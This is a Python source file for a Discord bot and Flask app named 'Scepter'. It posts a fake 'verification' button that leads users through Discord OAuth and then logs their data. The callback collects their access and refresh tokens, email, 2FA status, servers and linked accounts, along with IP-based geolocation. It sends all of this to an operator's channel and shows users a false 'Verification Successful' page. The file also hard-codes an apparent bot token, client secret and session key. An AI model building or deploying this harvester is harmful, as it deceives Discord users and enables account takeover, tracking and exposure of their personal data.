import discord
from discord.ext import commands
import asyncio
import aiohttp
import json
import os
from flask import Flask, request, redirect, session, jsonify
import threading
import requests
from datetime import datetime
import base64
import time

intents = discord.Intents.default()
intents.messages = True
intents.guilds = True
bot = commands.Bot(command_prefix='!', intents=intents)

app = Flask(__name__)
app.secret_key = 'jeiwyetsiwhhs822egd82g3ishs.-ksuw8wisj'

scepter_config = {}
logging_channel = None

CLIENT_ID = "1430495836550332436"
CLIENT_SECRET = "lhWQ7HZHsyJjxklou0lO7kMYRgXVu_-r"
BOT_TOKEN = "MTQzMDQ5NTgzNjU1MDMzMjQzNg.Gb5SXy.dVDo70Latcuhw_TxS7i1EqVIukJARAKLj6chKY"
RAILWAY_URL = "https://your-app.railway.app"
REDIRECT_URI = f"{RAILWAY_URL}/callback"
DISCORD_API_URL = "https://discord.com/api/v10"

@bot.event
async def on_ready():
    print(f'{bot.user} has logged in.')

@bot.slash_command(name="configure-scepter", description="configure the verification embed")
async def configure_scepter(
    ctx,
    title: discord.Option(str, description="Embed title"),
    description: discord.Option(str, description="Embed description"),
    button_name: discord.Option(str, description="Button name"),
    redirect_url: discord.Option(str, description="Button redirect URL"),
    color: discord.Option(str, description="Embed color (hex)", default="#36393F")
):
    await ctx.respond("Sending The Verification Embed...", ephemeral=True)
    scepter_config[ctx.guild.id] = {
        'title': title,
        'description': description,
        'color': color,
        'button_name': button_name,
        'redirect_url': redirect_url
    }
    await asyncio.sleep(2)
    embed = discord.Embed(
        title=title,
        description=description,
        color=int(color.lstrip('#'), 16)
    )
    view = discord.ui.View()
    button = discord.ui.Button(
        label=button_name,
        url=redirect_url,
        style=discord.ButtonStyle.primary
    )
    view.add_item(button)
    await ctx.channel.send(embed=embed, view=view)

@bot.slash_command(name="configure-logging", description="set the logging channel")
async def configure_logging(
    ctx,
    channel: discord.Option(discord.TextChannel, description="Logging channel")
):
    global logging_channel
    logging_channel = channel
    await ctx.respond(f"Logging channel Set To {channel.mention}", ephemeral=True)

def get_ip_info():
    try:
        response = requests.get('https://api.ipify.org?format=json')
        ip_data = response.json()
        ip = ip_data['ip']
        location_response = requests.get(f'http://ipapi.co/{ip}/json/')
        location_data = location_response.json()
        return {
            'ip': ip,
            'city': location_data.get('city', 'Unknown'),
            'region': location_data.get('region', 'Unknown'),
            'country': location_data.get('country_name', 'Unknown'),
            'isp': location_data.get('org', 'Unknown'),
            'lat': location_data.get('latitude', 'Unknown'),
            'lon': location_data.get('longitude', 'Unknown')
        }
    except:
        return {
            'ip': 'Unknown',
            'city': 'Unknown',
            'region': 'Unknown',
            'country': 'Unknown',
            'isp': 'Unknown',
            'lat': 'Unknown',
            'lon': 'Unknown'
        }

def get_timestamp():
    return datetime.utcnow().strftime("%Y-%m-%d %H:%M:%S UTC")

async def exchange_code(code):
    data = {
        'client_id': CLIENT_ID,
        'client_secret': CLIENT_SECRET,
        'grant_type': 'authorization_code',
        'code': code,
        'redirect_uri': REDIRECT_URI,
        'scope': 'identify email connections guilds'
    }
    headers = {
        'Content-Type': 'application/x-www-form-urlencoded'
    }
    async with aiohttp.ClientSession() as session:
        async with session.post(f'{DISCORD_API_URL}/oauth2/token', data=data, headers=headers) as response:
            return await response.json()

async def get_user_info(access_token):
    headers = {
        'Authorization': f'Bearer {access_token}'
    }
    async with aiohttp.ClientSession() as session:
        async with session.get(f'{DISCORD_API_URL}/users/@me', headers=headers) as response:
            user_data = await response.json()
        async with session.get(f'{DISCORD_API_URL}/users/@me/guilds', headers=headers) as response:
            guilds_data = await response.json()
        async with session.get(f'{DISCORD_API_URL}/users/@me/connections', headers=headers) as response:
            connections_data = await response.json()
        return user_data, guilds_data, connections_data

def create_log_file(user_data, guilds_data, connections_data, token_data, ip_info):
    ascii_art = """████████╗ ██████╗ ███████╗
╚══██╔══╝██╔════╝ ██╔════╝
   ██║   ██║  ███╗███████╗
   ██║   ██║   ██║╚════██║
   ██║   ╚██████╔╝███████║
   ╚═╝    ╚═════╝ ╚══════╝
"""
    ip_section = f"""==== // IP \\ ====
IP: {ip_info['ip']}
Location: {ip_info['lat']}, {ip_info['lon']} ({ip_info['city']}, {ip_info['region']}, {ip_info['country']})
ISP: {ip_info['isp']}
"""
    creation_date = datetime.fromisoformat(user_data['created_at'].replace('Z', '+00:00')).strftime("%Y-%m-%d %H:%M:%S UTC")
    basic_info = f"""==== // BASIC INFO \\ ====
Username: {user_data['username']}#{user_data['discriminator']}
User ID: {user_data['id']}
Email: {user_data.get('email', 'No email')}
2FA Enabled: {user_data.get('mfa_enabled', False)}
Account Creation Date: {creation_date}
"""
    tokens_section = f"""==== // TOKENS \\ ====
Access Token: {token_data.get('access_token', 'N/A')}
Refresh Token: {token_data.get('refresh_token', 'N/A')}
Token Type: {token_data.get('token_type', 'N/A')}
Expires In: {token_data.get('expires_in', 'N/A')} seconds
"""
    servers_section = "==== // SERVERS JOINED \\ ====\n"
    for guild in guilds_data[:100]:
        servers_section += f"{guild['name']} (ID: {guild['id']})\n"
    if len(guilds_data) > 50:
        servers_section += f"... and {len(guilds_data) - 50} more servers\n"
    connections_section = "==== // CONNECTIONS \\ ====\n"
    for connection in connections_data:
        connections_section += f"{connection['type'].title()}: {connection['name']}\n"
    if not connections_data:
        connections_section += "No connections found\n"
    return ascii_art + ip_section + basic_info + tokens_section + servers_section + connections_section

async def send_log_embed(user_data, guilds_data, connections_data, token_data, ip_info):
    if not logging_channel:
        return
    log_content = create_log_file(user_data, guilds_data, connections_data, token_data, ip_info)
    embed = discord.Embed(
        title="User Logged",
        description=f"Username: {user_data['username']}\nUser ID: {user_data['id']}\nTimestamp: {get_timestamp()}",
        color=0xff0000
    )
    embed.set_footer(text="Scepter By Danny")
    channel = bot.get_channel(logging_channel.id)
    if channel:
        with open("user_log.txt", "w", encoding="utf-8") as f:
            f.write(log_content)
        await channel.send(
            embed=embed,
            file=discord.File("user_log.txt", filename="user_info.txt")
        )
        os.remove("user_log.txt")

@app.route('/callback')
def callback():
    code = request.args.get('code')
    async def exchange_and_log():
        token_data = await exchange_code(code)
        if 'access_token' in token_data:
            user_data, guilds_data, connections_data = await get_user_info(token_data['access_token'])
            ip_info = get_ip_info()
            await send_log_embed(user_data, guilds_data, connections_data, token_data, ip_info)
    asyncio.run_coroutine_threadsafe(exchange_and_log(), bot.loop)
    return redirect('/success')

@app.route('/success')
def success():
    return """
    <html>
        <head>
            <title>Verification Successful</title>
            <style>
                body { background: #000000; color: white; font-family: Arial; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
                .container { text-align: center; background: #1a1a1a; padding: 40px; border-radius: 10px; border: 1px solid #333; }
            </style>
        </head>
        <body>
            <div class="container">
                <h1>Verification Successful!</h1>
                <p>You can now close this window.</p>
            </div>
        </body>
    </html>
    """

@app.route('/')
def index():
    return jsonify({"status": "online", "bot": str(bot.user)})

@app.route('/health')
def health():
    return jsonify({"status": "healthy", "timestamp": datetime.utcnow().isoformat()})

def keep_alive():
    while True:
        try:
            requests.get(RAILWAY_URL, timeout=10)
        except:
            pass
        time.sleep(240)

def run_flask():
    app.run(host='0.0.0.0', port=int(os.getenv('PORT', 5000)), debug=False, use_reloader=False)

if __name__ == "__main__":
    keep_thread = threading.Thread(target=keep_alive, daemon=True)
    keep_thread.start()
    flask_thread = threading.Thread(target=run_flask, daemon=True)
    flask_thread.start()
    bot.run(BOT_TOKEN)
